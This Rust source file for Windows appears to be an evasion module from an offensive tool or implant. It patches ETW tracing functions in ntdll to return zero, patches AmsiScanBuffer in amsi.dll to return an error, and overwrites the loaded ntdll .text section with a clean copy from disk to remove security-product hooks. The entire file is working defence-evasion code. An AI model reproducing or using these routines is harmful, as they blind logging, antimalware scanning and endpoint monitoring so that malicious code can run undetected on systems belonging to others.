use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::Storage::FileSystem::*;
use windows_sys::Win32::System::LibraryLoader::*;
use windows_sys::Win32::System::Memory::*;

pub fn blind_etw() -> bool {
    let targets: &[&[u8]] = &[
        b"EtwEventWrite\0",
        b"EtwEventWriteFull\0",
        b"EtwEventWriteEx\0",
        b"NtTraceEvent\0",
    ];
    unsafe {
        let ntdll = GetModuleHandleA(b"ntdll.dll\0".as_ptr());
        if ntdll == 0 {
            return false;
        }
        let mut ok = false;
        for t in targets {
            if let Some(a) = GetProcAddress(ntdll, t.as_ptr()) {
                if patch_ret_zero(a as *mut u8) {
                    ok = true;
                }
            }
        }
        ok
    }
}

pub fn blind_amsi() -> bool {
    unsafe {
        let amsi = LoadLibraryA(b"amsi.dll\0".as_ptr());
        if amsi == 0 {
            return false;
        }
        if let Some(a) = GetProcAddress(amsi, b"AmsiScanBuffer\0".as_ptr()) {
            return patch_amsi(a as *mut u8);
        }
        false
    }
}

pub fn unhook_ntdll() -> bool {
    unsafe {
        let sys = crate::utils::win32::get_system_dir();
        let path = format!("{}\\ntdll.dll\0", sys);

        let file = CreateFileA(
            path.as_ptr(),
            0x80000000, // GENERIC_READ
            1,          // FILE_SHARE_READ
            std::ptr::null(),
            3, // OPEN_EXISTING
            0,
            0,
        );
        if file == INVALID_HANDLE_VALUE {
            return false;
        }

        let mapping = CreateFileMappingA(
            file,
            std::ptr::null(),
            2, // PAGE_READONLY
            0,
            0,
            std::ptr::null(),
        );
        if mapping == 0 {
            CloseHandle(file);
            return false;
        }

        let view = MapViewOfFile(
            mapping,
            4, // FILE_MAP_READ
            0,
            0,
            0,
        );

        // In windows-sys 0.52, MapViewOfFile returns MEMORY_MAPPED_VIEW_ADDRESS
        // which has a .Value field that is *mut c_void
        if view.Value.is_null() {
            CloseHandle(mapping);
            CloseHandle(file);
            return false;
        }

        let loaded = GetModuleHandleA(b"ntdll.dll\0".as_ptr()) as *mut u8;
        let e_lfanew = *(loaded.add(0x3C) as *const i32) as usize;
        let nt = loaded.add(e_lfanew);
        let sec_count = *(nt.add(6) as *const u16) as usize;
        let opt_sz = *(nt.add(20) as *const u16) as usize;
        let first_sec = nt.add(24 + opt_sz);

        for i in 0..sec_count {
            let sec = first_sec.add(i * 40);
            let name = std::slice::from_raw_parts(sec, 5);
            if name == b".text" {
                let vsz = *(sec.add(8) as *const u32) as usize;
                let va = *(sec.add(12) as *const u32) as usize;
                let raw = *(sec.add(20) as *const u32) as usize;
                let dst = loaded.add(va);
                let src = (view.Value as *const u8).add(raw);
                let mut old = 0u32;
                VirtualProtect(dst as _, vsz, PAGE_EXECUTE_READWRITE, &mut old);
                std::ptr::copy_nonoverlapping(src, dst, vsz);
                VirtualProtect(dst as _, vsz, old, &mut old);
                break;
            }
        }

        UnmapViewOfFile(view);
        CloseHandle(mapping);
        CloseHandle(file);
        true
    }
}

unsafe fn patch_ret_zero(addr: *mut u8) -> bool {
    let patch: [u8; 3] = [0x31, 0xC0, 0xC3]; // xor eax,eax; ret
    let mut old = 0u32;
    if VirtualProtect(addr as _, 3, PAGE_EXECUTE_READWRITE, &mut old) == 0 {
        return false;
    }
    std::ptr::copy_nonoverlapping(patch.as_ptr(), addr, 3);
    VirtualProtect(addr as _, 3, old, &mut old);
    true
}

unsafe fn patch_amsi(addr: *mut u8) -> bool {
    // mov eax, 0x80070057 (E_INVALIDARG); ret
    let patch: [u8; 6] = [0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3];
    let mut old = 0u32;
    if VirtualProtect(addr as _, 6, PAGE_EXECUTE_READWRITE, &mut old) == 0 {
        return false;
    }
    std::ptr::copy_nonoverlapping(patch.as_ptr(), addr, 6);
    VirtualProtect(addr as _, 6, old, &mut old);
    true
}
